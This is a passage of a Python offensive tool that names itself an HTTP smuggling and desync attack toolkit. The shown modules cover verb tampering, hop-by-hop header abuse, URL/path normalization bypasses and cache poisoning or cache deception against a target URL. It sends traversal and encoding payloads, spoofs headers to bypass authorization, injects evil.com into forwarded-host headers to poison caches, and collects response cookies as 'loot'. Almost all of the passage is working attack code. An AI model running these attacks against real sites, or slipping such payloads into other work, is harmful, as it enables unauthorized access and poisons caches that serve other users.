                raw_payload = f"CONNECT {mhost}:{mport} HTTP/1.1\r\nHost: {mhost}\r\n\r\n"
                resp_bytes, elapsed = raw_http_request(mhost, mport, raw_payload, scheme == "https", timeout=args.timeout)
                status_code = 0
                resp_str = resp_bytes.decode("latin-1", errors="replace")
                match = re.search(r"HTTP/\d\.\d (\d+)", resp_str)
                if match:
                    status_code = int(match.group(1))
                body_len = len(resp_str)
                allow_header = ""
            else:
                resp = session.request(method, args.url, timeout=args.timeout)
                status_code = resp.status_code
                body_len = len(resp.text)
                allow_header = resp.headers.get("Allow", "")
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"CAPTURED ({method})")

            results_table.append({
                "method": method,
                "status": status_code,
                "length": body_len,
                "allow": allow_header,
            })

            # Classify the finding
            if method in ("TRACE",) and status_code == 200:
                finding = {
                    "type": "dangerous_method",
                    "method": method,
                    "severity": "MEDIUM",
                    "evidence": f"TRACE returned HTTP {status_code}",
                    "description": "TRACE enabled - Cross-Site Tracing (XST) risk"
                }
                findings.append(finding)
                print_finding(f"TRACE Enabled", "MEDIUM", finding, args.verbose)
            elif method in ("PUT", "DELETE") and status_code in (200, 201, 204):
                finding = {
                    "type": "dangerous_method",
                    "method": method,
                    "severity": "HIGH",
                    "evidence": f"{method} returned HTTP {status_code}",
                    "description": f"Dangerous method {method} is allowed"
                }
                findings.append(finding)
                print_finding(f"Dangerous Method: {method}", "HIGH", finding, args.verbose)
            elif baseline_status in (401, 403) and status_code in (200, 201, 204):
                finding = {
                    "type": "auth_bypass",
                    "method": method,
                    "severity": "CRITICAL",
                    "evidence": f"GET returned {baseline_status}, but {method} returned {status_code}",
                    "description": f"Auth bypass via {method} - access control only checks GET"
                }
                findings.append(finding)
                print_finding(f"AUTH BYPASS via {method}", "CRITICAL", finding, args.verbose)

            color = C.G if status_code in (200, 201, 204) else C.Y if status_code in (301, 302, 405) else C.R if status_code in (401, 403) else C.D
            print(f"  {color}{method:12s} -> HTTP {status_code:3d}  ({body_len} bytes){C.X}" + (f"  Allow: {allow_header}" if allow_header else ""))

        except Exception as e:
            results_table.append({"method": method, "status": "ERROR", "length": 0, "allow": ""})
            if args.verbose:
                print(f"  {C.R}{method:12s} -> ERROR: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Verb Tampering Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    allowed = [r for r in results_table if isinstance(r["status"], int) and r["status"] in (200, 201, 204)]
    blocked = [r for r in results_table if isinstance(r["status"], int) and r["status"] in (401, 403, 405)]
    print(f"  Allowed ({len(allowed)}): {', '.join(r['method'] for r in allowed)}")
    print(f"  Blocked ({len(blocked)}): {', '.join(r['method'] for r in blocked)}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f.get('description','')}{C.X}")

    result = {"module": "verb", "target": args.url, "findings": findings, "methods": results_table}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 5: Hop-by-Hop Header Abuse (hop)
# ======================================================================

def mod_hop(args):
    """Test hop-by-hop header abuse for proxy manipulation."""
    print(f"\n{C.B}[*] Module: Hop-by-Hop Header Abuse{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    # Get baseline
    print(f"\n{C.Y}[*] Getting baseline response...{C.X}")
    try:
        baseline = session.get(args.url, timeout=args.timeout)
        baseline_status = baseline.status_code
        baseline_headers = dict(baseline.headers)
        baseline_body = baseline.text
        print(f"  Baseline: HTTP {baseline_status}, headers: {len(baseline_headers)}")
        loot = extract_cookies(baseline)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}Baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_headers = {}
        baseline_body = ""

    # Headers to attempt stripping via hop-by-hop
    headers_to_strip = [
        "X-Forwarded-For",
        "X-Real-IP",
        "X-Forwarded-Host",
        "X-Forwarded-Proto",
        "Authorization",
        "Cookie",
        "X-Api-Key",
        "X-CSRF-Token",
        "X-Request-ID",
        "Cache-Control",
        "If-None-Match",
        "If-Modified-Since",
        "Accept-Encoding",
        "Accept",
    ]

    if args.strip_headers:
        headers_to_strip = args.strip_headers + headers_to_strip

    # ── Test 1: Connection header with listed headers ──
    print(f"\n{C.Y}[*] Testing hop-by-hop header stripping via Connection header...{C.X}")

    for strip_header in headers_to_strip:
        try:
            # Send request with Connection listing the header to strip
            test_headers = {
                "Connection": f"close, {strip_header}",
                strip_header: "HOP_BY_HOP_TEST_VALUE",
            }
            resp = session.get(
                args.url,
                headers=test_headers,
                timeout=args.timeout
            )
            loot = extract_cookies(resp)
            if loot:
                print_loot(loot)

            # Check if response changed
            status_changed = resp.status_code != baseline_status
            body_changed = resp.text != baseline_body
            headers_changed = dict(resp.headers) != baseline_headers

            # If stripping auth-related headers changes response, that's a finding
            auth_headers = ["authorization", "cookie", "x-api-key", "x-csrf-token"]
            if strip_header.lower() in auth_headers and status_changed:
                sev = "HIGH"
                finding = {
                    "type": "hop_bypass",
                    "header": strip_header,
                    "severity": sev,
                    "evidence": f"Connection: close, {strip_header} -> status changed from {baseline_status} to {resp.status_code}",
                    "description": f"Proxy may strip {strip_header} via hop-by-hop - auth bypass risk"
                }
                findings.append(finding)
                print_finding(f"Hop-by-Hop Auth Strip: {strip_header}", sev, finding, args.verbose)
            elif status_changed or (body_changed and abs(len(resp.text) - len(baseline_body)) > 50):
                sev = "MEDIUM"
                finding = {
                    "type": "hop_behavior",
                    "header": strip_header,
                    "severity": sev,
                    "evidence": f"Connection: close, {strip_header} -> HTTP {resp.status_code} ({len(resp.text)} bytes vs {len(baseline_body)} baseline)",
                    "description": f"Hop-by-hop listing {strip_header} changes response"
                }
                findings.append(finding)
                print_finding(f"Hop-by-Hop Behavior Change: {strip_header}", sev, finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] Connection: close, {strip_header} -> no change{C.X}")

        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {strip_header}: {e}{C.X}")

    # ── Test 2: Multiple Connection headers ──
    print(f"\n{C.Y}[*] Testing multiple Connection header values...{C.X}")
    scheme, host_raw, port, path_raw = parse_url(args.url)
    use_ssl = scheme == "https"
    host_h = f"{host_raw}:{port}" if port not in (80, 443) else host_raw

    multi_conn_payload = (
        f"GET {path_raw} HTTP/1.1\r\n"
        f"Host: {host_h}\r\n"
        f"Connection: keep-alive, X-Forwarded-For\r\n"
        f"X-Forwarded-For: 127.0.0.1\r\n"
        f"\r\n"
    )
    resp_bytes, elapsed = raw_http_request(host_raw, port, multi_conn_payload, use_ssl, timeout=args.timeout)
    resp_str = resp_bytes.decode("latin-1", errors="replace")

    if "127.0.0.1" not in resp_str and baseline_body and "127.0.0.1" not in baseline_body:
        if args.verbose:
            print(f"  {C.D}[-] X-Forwarded-For not reflected (may have been stripped){C.X}")
    elif "127.0.0.1" in resp_str:
        finding = {
            "type": "hop_xff_passthrough",
            "severity": "LOW",
            "evidence": "X-Forwarded-For passed through despite being in Connection header",
            "description": "Proxy does not strip hop-by-hop headers listed in Connection"
        }
        findings.append(finding)
        print_finding("Hop-by-Hop Not Stripped", "LOW", finding, args.verbose)

    # ── Test 3: Cache poisoning via stripped headers ──
    print(f"\n{C.Y}[*] Testing cache behavior with hop-by-hop headers...{C.X}")
    cache_headers_to_strip = ["Accept-Encoding", "Accept-Language", "Accept"]
    for strip_hdr in cache_headers_to_strip:
        try:
            resp1 = session.get(args.url, timeout=args.timeout)
            resp2 = session.get(
                args.url,
                headers={"Connection": f"close, {strip_hdr}", strip_hdr: "POISON_TEST"},
                timeout=args.timeout
            )
            cache_hit1 = resp1.headers.get("X-Cache", resp1.headers.get("CF-Cache-Status", ""))
            cache_hit2 = resp2.headers.get("X-Cache", resp2.headers.get("CF-Cache-Status", ""))

            if cache_hit1 != cache_hit2:
                finding = {
                    "type": "hop_cache",
                    "header": strip_hdr,
                    "severity": "MEDIUM",
                    "evidence": f"Cache status changed: '{cache_hit1}' -> '{cache_hit2}' when stripping {strip_hdr}",
                    "description": f"Cache behavior differs with hop-by-hop stripping of {strip_hdr}"
                }
                findings.append(finding)
                print_finding(f"Hop-by-Hop Cache Change: {strip_hdr}", "MEDIUM", finding, args.verbose)
            elif args.verbose:
                print(f"  {C.D}[-] {strip_hdr}: cache status unchanged ({cache_hit1}){C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {strip_hdr}: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Hop-by-Hop Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('description','')}{C.X}")
    else:
        print(f"  {C.G}No hop-by-hop vulnerabilities detected.{C.X}")

    result = {"module": "hop", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 6: URL/Path Normalization (normalize)
# ======================================================================

def mod_normalize(args):
    """Test URL/path normalization and parser differential attacks."""
    print(f"\n{C.B}[*] Module: URL/Path Normalization Attacks{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    parsed = urlparse(args.url)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    target_path = parsed.path.rstrip("/")

    # Get baseline
    print(f"\n{C.Y}[*] Getting baseline response...{C.X}")
    try:
        baseline = session.get(args.url, timeout=args.timeout, allow_redirects=False)
        baseline_status = baseline.status_code
        baseline_len = len(baseline.text)
        print(f"  Baseline: HTTP {baseline_status}, {baseline_len} bytes")
        loot = extract_cookies(baseline)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}Baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_len = 0

    # Define normalization payloads relative to target path
    path_payloads = []

    # Path traversal encodings
    if target_path:
        segments = target_path.strip("/").split("/")
        if len(segments) >= 1:
            last = segments[-1]
            parent = "/".join(segments[:-1])
            # Standard traversal
            path_payloads.append((f"/{parent}/../{'/'.join(segments)}", "Path traversal with /../"))
            path_payloads.append((f"/{parent}/%2e%2e/{last}", "URL-encoded ../"))
            path_payloads.append((f"/{parent}/%252e%252e/{last}", "Double-encoded ../"))
            path_payloads.append((f"/{parent}/..%2f{last}", "Mixed encoding traversal"))

    # Case variations
    path_payloads.append((target_path.upper(), "Uppercase path"))
    path_payloads.append((target_path.lower(), "Lowercase path"))
    if target_path:
        path_payloads.append((target_path[0].upper() + target_path[1:], "Title-case path"))

    # Trailing items
    path_payloads.append((target_path + "/", "Trailing slash"))
    path_payloads.append((target_path + "//", "Double trailing slash"))
    path_payloads.append((target_path + "/.", "Trailing /."))
    path_payloads.append((target_path + "/..", "Trailing /.."))
    path_payloads.append((target_path + "/./", "Trailing /./"))
    path_payloads.append((target_path + "%20", "Trailing space (encoded)"))
    path_payloads.append((target_path + "%00", "Null byte"))
    path_payloads.append((target_path + "%00.json", "Null byte + extension"))
    path_payloads.append((target_path + ".json", "Extension append .json"))
    path_payloads.append((target_path + ".html", "Extension append .html"))

    # Semicolon/fragment tricks (Java web servers)
    path_payloads.append((target_path + ";", "Semicolon suffix"))
    path_payloads.append((target_path + ";.css", "Semicolon + extension"))
    path_payloads.append((target_path + "..;/", "Tomcat ..;/ bypass"))
    path_payloads.append((target_path + "%23", "URL-encoded #"))

    # Backslash normalization
    if "/" in target_path:
        path_payloads.append((target_path.replace("/", "\\"), "Backslash path"))
        path_payloads.append((target_path.replace("/", "%5c"), "Encoded backslash"))

    # Unicode normalization
    path_payloads.append((target_path.replace("/", "/%c0%af"), "Overlong UTF-8 /"))
    path_payloads.append((target_path.replace("/", "/%ef%bc%8f"), "Unicode fullwidth /"))

    # Reverse proxy path prefix confusion
    path_payloads.append(("/" + target_path.lstrip("/"), "Normalized path"))
    path_payloads.append(("//" + target_path.lstrip("/"), "Double-slash prefix"))
    path_payloads.append(("/./" + target_path.lstrip("/"), "Dot-slash prefix"))

    # X-Original-URL / X-Rewrite-URL headers
    print(f"\n{C.Y}[*] Testing path override headers...{C.X}")
    override_headers = [
        ("X-Original-URL", target_path),
        ("X-Rewrite-URL", target_path),
        ("X-Custom-IP-Authorization", "127.0.0.1"),
        ("X-Forwarded-For", "127.0.0.1"),
        ("X-Real-IP", "127.0.0.1"),
    ]

    for hdr_name, hdr_val in override_headers:
        try:
            # Request a different path but with override header pointing to target
            resp = session.get(
                f"{base_url}/",
                headers={hdr_name: hdr_val},
                timeout=args.timeout,
                allow_redirects=False
            )
            loot = extract_cookies(resp)
            print_loot(loot)

            # If we get the same response as the target, the header worked
            if abs(len(resp.text) - baseline_len) < 50 and resp.status_code == baseline_status:
                finding = {
                    "type": "path_override",
                    "header": hdr_name,
                    "severity": "HIGH",
                    "evidence": f"GET / + {hdr_name}: {hdr_val} -> same response as {target_path}",
                    "description": f"Path override via {hdr_name} header"
                }
                findings.append(finding)
                print_finding(f"Path Override: {hdr_name}", "HIGH", finding, args.verbose)
            elif resp.status_code == 200 and baseline_status in (401, 403):
                finding = {
                    "type": "auth_bypass_header",
                    "header": hdr_name,
                    "severity": "CRITICAL",
                    "evidence": f"{hdr_name}: {hdr_val} changed {baseline_status} -> {resp.status_code}",
                    "description": f"Auth bypass via {hdr_name}"
                }
                findings.append(finding)
                print_finding(f"AUTH BYPASS: {hdr_name}", "CRITICAL", finding, args.verbose)
            elif args.verbose:
                print(f"  {C.D}[-] {hdr_name}: HTTP {resp.status_code} (baseline: {baseline_status}){C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {hdr_name}: {e}{C.X}")

    # ── Test path payloads ──
    print(f"\n{C.Y}[*] Testing {len(path_payloads)} path normalization variants...{C.X}")

    for payload_path, desc in path_payloads:
        test_url = f"{base_url}{payload_path}"
        try:
            resp = session.get(test_url, timeout=args.timeout, allow_redirects=False)
            loot = extract_cookies(resp)
            if loot:
                print_loot(loot, f"CAPTURED ({desc})")

            status_diff = resp.status_code != baseline_status
            len_diff = abs(len(resp.text) - baseline_len) > 50

            # Access control bypass: blocked path accessible via normalization
            if baseline_status in (401, 403) and resp.status_code in (200, 201, 204):
                finding = {
                    "type": "path_bypass",
                    "path": payload_path,
                    "severity": "CRITICAL",
                    "evidence": f"{payload_path} -> HTTP {resp.status_code} (baseline: {baseline_status})",
                    "description": f"Path normalization bypass: {desc}"
                }
                findings.append(finding)
                print_finding(f"PATH BYPASS: {desc}", "CRITICAL", finding, args.verbose)
            elif status_diff and resp.status_code in (200, 201, 204):
                sev = "MEDIUM"
                finding = {
                    "type": "path_normalization",
                    "path": payload_path,
                    "severity": sev,
                    "evidence": f"{payload_path} -> HTTP {resp.status_code} (baseline: {baseline_status})",
                    "description": f"Path normalization inconsistency: {desc}"
                }
                findings.append(finding)
                print_finding(f"Path Normalization: {desc}", sev, finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] {desc}: HTTP {resp.status_code}{C.X}")

        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {desc}: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Path Normalization Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('description','')}{C.X}")
    else:
        print(f"  {C.G}No path normalization vulnerabilities detected.{C.X}")

    result = {"module": "normalize", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 7: HTTP Cache Poisoning (cachepois)
# ======================================================================

def mod_cachepois(args):
    """Test HTTP cache poisoning and web cache deception."""
    print(f"\n{C.B}[*] Module: HTTP Cache Poisoning{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    parsed = urlparse(args.url)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    target_path = parsed.path or "/"

    # Get baseline + detect caching
    print(f"\n{C.Y}[*] Getting baseline and detecting cache behavior...{C.X}")
    cache_indicators = {}
    try:
        resp1 = session.get(args.url, timeout=args.timeout)
        time.sleep(1)
        resp2 = session.get(args.url, timeout=args.timeout)

        for hdr in ["X-Cache", "CF-Cache-Status", "Age", "Cache-Control",
                     "X-Cache-Hits", "X-Varnish", "X-Served-By", "Via",
                     "X-Cache-Status", "Fastly-Debug-Digest"]:
            val1 = resp1.headers.get(hdr, "")
            val2 = resp2.headers.get(hdr, "")
            if val1 or val2:
                cache_indicators[hdr] = (val1, val2)
                print(f"  {C.W}{hdr}: {val1} -> {val2}{C.X}")

        baseline_status = resp1.status_code
        baseline_body = resp1.text
        print(f"  Baseline: HTTP {baseline_status}, {len(baseline_body)} bytes")
        loot = extract_cookies(resp1)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}Baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_body = ""
        resp1 = None

    # Detect if caching is present
    caching_detected = False
    for hdr, (v1, v2) in cache_indicators.items():
        if any(kw in (v1 + v2).upper() for kw in ["HIT", "MISS", "CACHED"]):
            caching_detected = True
            break
        if hdr == "Age" and v2 and int(v2) > 0:
            caching_detected = True
            break

    if caching_detected:
        print(f"  {C.G}[+] Caching detected!{C.X}")
    else:
        print(f"  {C.Y}[~] No obvious caching detected (testing anyway){C.X}")

    # ── Test 1: Unkeyed header poisoning ──
    print(f"\n{C.Y}[*] Testing unkeyed header poisoning...{C.X}")

    poison_headers = [
        ("X-Forwarded-Host", "evil.com", "X-Forwarded-Host reflection"),
        ("X-Forwarded-Scheme", "nothttps", "X-Forwarded-Scheme override"),
        ("X-Forwarded-Proto", "http", "X-Forwarded-Proto downgrade"),
        ("X-Original-URL", "/evil-path", "X-Original-URL override"),
        ("X-Rewrite-URL", "/evil-path", "X-Rewrite-URL override"),
        ("X-Host", "evil.com", "X-Host reflection"),
        ("X-Forwarded-Server", "evil.com", "X-Forwarded-Server reflection"),
        ("X-Forwarded-Port", "1337", "X-Forwarded-Port override"),
    ]

    if args.poison_header:
        for ph in args.poison_header:
            if ":" in ph:
                k, v = ph.split(":", 1)
                poison_headers.insert(0, (k.strip(), v.strip(), f"Custom: {k.strip()}"))

    # Use a cache buster to isolate tests
    cache_buster = 0
    for hdr_name, hdr_val, desc in poison_headers:
        cache_buster += 1
        buster_url = f"{args.url}{'&' if '?' in args.url else '?'}cb={cache_buster}"

        try:
            # Send poisoned request
            resp = session.get(
                buster_url,
                headers={hdr_name: hdr_val},
                timeout=args.timeout
            )
            loot = extract_cookies(resp)
            if loot:
                print_loot(loot)

            # Check if the poisoned value appears in response
            reflected = hdr_val in resp.text or hdr_val in str(resp.headers)

            if reflected:
                # Now check if the poison sticks in cache - request WITHOUT the header
                time.sleep(0.5)
                resp2 = session.get(buster_url, timeout=args.timeout)
                cached_poison = hdr_val in resp2.text or hdr_val in str(resp2.headers)

                if cached_poison:
                    finding = {
                        "type": "cache_poisoning",
                        "header": hdr_name,
                        "value": hdr_val,
                        "severity": "CRITICAL",
                        "evidence": f"{hdr_name}: {hdr_val} reflected AND cached",
                        "description": f"Cache poisoning via {desc} - poison persists in cache"
                    }
                    findings.append(finding)
                    print_finding(f"CACHE POISONING: {desc}", "CRITICAL", finding, args.verbose)
                else:
                    finding = {
                        "type": "unkeyed_reflection",
                        "header": hdr_name,
                        "severity": "MEDIUM",
                        "evidence": f"{hdr_name}: {hdr_val} reflected but not cached",
                        "description": f"Unkeyed header reflection via {desc}"
                    }
                    findings.append(finding)
                    print_finding(f"Unkeyed Reflection: {desc}", "MEDIUM", finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] {desc}: not reflected{C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {desc}: {e}{C.X}")

    # ── Test 2: Web Cache Deception ──
    print(f"\n{C.Y}[*] Testing web cache deception...{C.X}")

    deception_suffixes = [
        "/nonexistent.css",
        "/nonexistent.js",
        "/nonexistent.jpg",
        "/nonexistent.png",
        "/nonexistent.gif",
        "/nonexistent.ico",
        "/nonexistent.svg",
        "/nonexistent.woff2",
    ]

    for suffix in deception_suffixes:
        deception_url = args.url.rstrip("/") + suffix
        try:
            resp = session.get(deception_url, timeout=args.timeout)
            cache_status = resp.headers.get("X-Cache", resp.headers.get("CF-Cache-Status", ""))

            # Check if the response contains user-specific data that got cached
            has_user_data = False
            user_indicators = ["user", "email", "account", "profile", "session", "token", "api_key"]
            for indicator in user_indicators:
                if indicator in resp.text.lower():
                    has_user_data = True
                    break

            if has_user_data and ("HIT" in cache_status.upper() or "CACHED" in cache_status.upper()):
                finding = {
                    "type": "cache_deception",
                    "path": deception_url,
                    "severity": "HIGH",
                    "evidence": f"User data cached at {suffix} (X-Cache: {cache_status})",
                    "description": f"Web cache deception: user-specific content cached at static extension"
                }
                findings.append(finding)
                print_finding(f"Cache Deception: {suffix}", "HIGH", finding, args.verbose)
            elif has_user_data:
                finding = {
                    "type": "potential_cache_deception",
                    "path": deception_url,
                    "severity": "LOW",
                    "evidence": f"User data in response at {suffix} (cache status: {cache_status or 'unknown'})",
                    "description": f"Potential cache deception if proxy caches static extensions"
                }
                findings.append(finding)
                print_finding(f"Potential Cache Deception: {suffix}", "LOW", finding, args.verbose)
            elif args.verbose:
                print(f"  {C.D}[-] {suffix}: status={resp.status_code}, cache={cache_status}{C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {suffix}: {e}{C.X}")

    # ── Test 3: Parameter cloaking ──
    print(f"\n{C.Y}[*] Testing parameter cloaking...{C.X}")

    cloak_payloads = [
        ("utm_content", "test;callback=evil", "Semicolon parameter cloaking"),
        ("cb", "1&evil=injected", "Ampersand injection in param"),
        ("x", "test%26evil%3dinjected", "URL-encoded & in param"),
    ]

    for param_name, param_val, desc in cloak_payloads:
        test_url = f"{args.url}{'&' if '?' in args.url else '?'}{param_name}={param_val}"
        try:
            resp = session.get(test_url, timeout=args.timeout)
            if "evil" in resp.text or "injected" in resp.text:
                finding = {
                    "type": "param_cloaking",
                    "param": param_name,
                    "severity": "MEDIUM",
                    "evidence": f"Cloaked parameter reflected: {desc}",
                    "description": desc
                }
                findings.append(finding)
                print_finding(f"Parameter Cloaking: {desc}", "MEDIUM", finding, args.verbose)
            elif args.verbose:
                print(f"  {C.D}[-] {desc}: not reflected{C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {desc}: {e}{C.X}")

    # ── Test 4: Cache key manipulation ──
    print(f"\n{C.Y}[*] Testing cache key manipulation...{C.X}")
    try:
        # Request with a unique query to get cache MISS
        unique_url = f"{args.url}{'&' if '?' in args.url else '?'}cachetest={int(time.time())}"
        resp_miss = session.get(unique_url, timeout=args.timeout)
        cache_miss = resp_miss.headers.get("X-Cache", resp_miss.headers.get("CF-Cache-Status", "NONE"))

        # Request same URL again to try cache HIT
        resp_hit = session.get(unique_url, timeout=args.timeout)
        cache_hit = resp_hit.headers.get("X-Cache", resp_hit.headers.get("CF-Cache-Status", "NONE"))

        print(f"  First request: {cache_miss}")
        print(f"  Second request: {cache_hit}")

        if "HIT" in cache_hit.upper() and "MISS" in cache_miss.upper():
            finding = {
                "type": "cache_confirmed",
                "severity": "INFO",
                "evidence": f"Cache MISS -> HIT confirmed for query-string variations",
                "description": "Cache is active and responds to query-string cache keys"
            }
            findings.append(finding)
            print_finding("Cache Active", "LOW", finding, args.verbose)
    except Exception as e:
        if args.verbose:
            print(f"  {C.R}[!] Cache key test failed: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Cache Poisoning Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('description','')}{C.X}")
    else:
        print(f"  {C.G}No cache poisoning vulnerabilities detected.{C.X}")

    result = {"module": "cachepois", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# Argument Parser
# ======================================================================

def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description="HTTP Smuggling / Desync Attack Toolkit v1.0",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s smuggle --url http://target.com/
  %(prog)s methodoverride --url http://target.com/admin --method DELETE
  %(prog)s headinject --url http://target.com/redirect?url=test
  %(prog)s verb --url http://target.com/admin --verbose
  %(prog)s hop --url http://target.com/api/me --cookies "session=abc"
  %(prog)s normalize --url http://target.com/admin
  %(prog)s cachepois --url http://target.com/ --poison-header "X-Forwarded-Host: evil.com"
        """
    )

    # Common args
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--url", required=True, help="Target URL")
    common.add_argument("--cookies", help='Cookies: "key1=val1; key2=val2"')
    common.add_argument("--headers", nargs="*", help='Extra headers: "Name: Value"')
    common.add_argument("--proxy", help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    common.add_argument("--timeout", type=int, default=10, help="Request timeout (default: 10)")
    common.add_argument("--verbose", "-v", action="store_true", help="Verbose output")
    common.add_argument("--output", "-o", help="Save results to JSON file")

    subparsers = parser.add_subparsers(dest="module", help="Attack module")

    # smuggle
    sp_smuggle = subparsers.add_parser("smuggle", parents=[common],
        help="HTTP request smuggling detection (CL.TE, TE.CL, TE.TE)")

    # methodoverride
    sp_method = subparsers.add_parser("methodoverride", parents=[common],
        help="HTTP method override/tunneling via headers & params")
    sp_method.add_argument("--method", default="DELETE",
        help="Target method to override to (default: DELETE)")

    # headinject
    sp_head = subparsers.add_parser("headinject", parents=[common],
        help="HTTP header injection / CRLF injection testing")

    # verb
    sp_verb = subparsers.add_parser("verb", parents=[common],
        help="HTTP verb tampering & method-based auth bypass")
    sp_verb.add_argument("--add-methods", nargs="*",
        help="Additional HTTP methods to test")

    # hop
    sp_hop = subparsers.add_parser("hop", parents=[common],
        help="Hop-by-hop header abuse for proxy manipulation")
    sp_hop.add_argument("--strip-headers", nargs="*",
        help="Additional headers to try stripping via Connection")

    # normalize
    sp_norm = subparsers.add_parser("normalize", parents=[common],
        help="URL/path normalization & parser differential attacks")

    # cachepois
    sp_cache = subparsers.add_parser("cachepois", parents=[common],
        help="HTTP cache poisoning & web cache deception")
    sp_cache.add_argument("--poison-header", nargs="*",
        help='Custom poison headers: "X-Header: value"')

    args = parser.parse_args()
    if not args.module:
        parser.print_help()
        sys.exit(1)

    module_map = {
        "smuggle": mod_smuggle,
        "methodoverride": mod_methodoverride,
        "headinject": mod_headinject,
        "verb": mod_verb,
        "hop": mod_hop,
        "normalize": mod_normalize,
        "cachepois": mod_cachepois,
    }

    try:
        module_map[args.module](args)
    except KeyboardInterrupt:
        print(f"\n{C.Y}[!] Interrupted by user{C.X}")
        sys.exit(130)
    except Exception as e:
        print(f"\n{C.R}[!] Fatal error: {e}{C.X}")
        if args.verbose:
            import traceback
            traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
